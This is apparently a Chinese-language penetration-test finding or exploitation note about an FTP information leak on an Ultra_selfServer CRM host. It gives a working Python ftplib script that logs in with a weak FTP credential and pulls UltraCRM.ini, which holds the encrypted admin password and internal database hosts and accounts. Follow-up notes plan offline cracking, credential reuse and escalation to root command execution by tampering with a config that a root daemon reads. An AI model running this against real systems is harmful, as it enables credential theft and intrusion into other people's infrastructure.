# Ultra_selfServer UltraCRM.ini FTP 非预期可读（admin 加密口令 + 数据源拓扑）

## 前置条件
- 目标 FTP 服务（vsFTPd 3.0.3）存在全盘读弱凭据账号（本例 uftp/ultratel，uid=1001，无 chroot）
- 文件 /home/ToneThink_v700/Ultra_selfServer/data/UltraCRM.ini 存在且 044 交叉可读（属主 0:0）
- 无需任何 Web/系统鉴权

## 复现命令（Python 3.10 ftplib）
```python
import ftplib
ftp = ftplib.FTP()
ftp.connect('TARGET_IP', 21)          # vsFTPd 3.0.3
ftp.login('uftp', 'ultratel')          # 判据: 230 Login successful.
buf = bytearray()
ftp.retrbinary('RETR /home/ToneThink_v700/Ultra_selfServer/data/UltraCRM.ini', buf.extend)
print(buf.decode('utf-8', 'ignore'))   # ~694 字节
```

## 命中判据（文件内容特征）
- `[LOGIN]` 段：`LOGIN_UID=admin`、`LOGIN_PWD=<16字节块Base64密文>`（如 5Vi3o+... 形态，可离线破解）
- `[AGENT]` 段：DATA_SRC_RPT / DATA_BASE_RPT（MSSQL sa 密文）、DATA_SRC_CRM:172.17.70.144:18306:mysql（root，密文对应 UltraTel@5266 形态明文）、DATA_BASE_CDR、DATA_BASE_LOG + DATA_SRC_LOG:168.168.168.203:mysql
- 价值：① 自服务平台管理登录口令（密文可离线破解）；② 跨环境内网库清单（MySQL/MSSQL 主机+库名+账号）完整外泄；③ 与 finding 2190 弱凭据、2195/2205 命令执行线共用通道，该 data 目录同时为 FTP 可写面（uid1001 STOR 实测成功）→ 可投递配置篡改/借 callthink_daemon（root 每 30 秒跑 bash startup_app.sh 读 startup/data/myapp.conf，mydaemon.pid 属主 0:0 实锤 root）升级为高权限命令执行

## 后续利用注意
- 密文均为 16 字节块 Base64（ECB/CBC 单块），同栈其他 ini/properties 中同字段同密文可互印证；拿到一个明文即通吃
- 泄露的内网 DB 主机（172.17.70.144 / 168.168.168.203 / 168.168.168.120 等）从公网**不可直连**（TCP 4 秒超时实测），凭据落点仅剩 FTP 可写面/应用面，别浪费时间去扫公网端口

## 失败常见原因
- vsftpd 对该路径加了 allow/deny 规则或 ini 被移走 → RETR 550，结论作废
- 管理口令被轮转 → 密文破解价值下降，但数据源拓扑仍有效
- FTP 账号被禁用/密码轮转 → 230 变 530，先回到弱凭据线重新取账号

## 证伪条件
若 vsftpd 对 Ultra_selfServer/data 路径加了 allow/deny 或 ini 被移走，本结论作废；若密文口令被轮转，破解/篡改价值下降。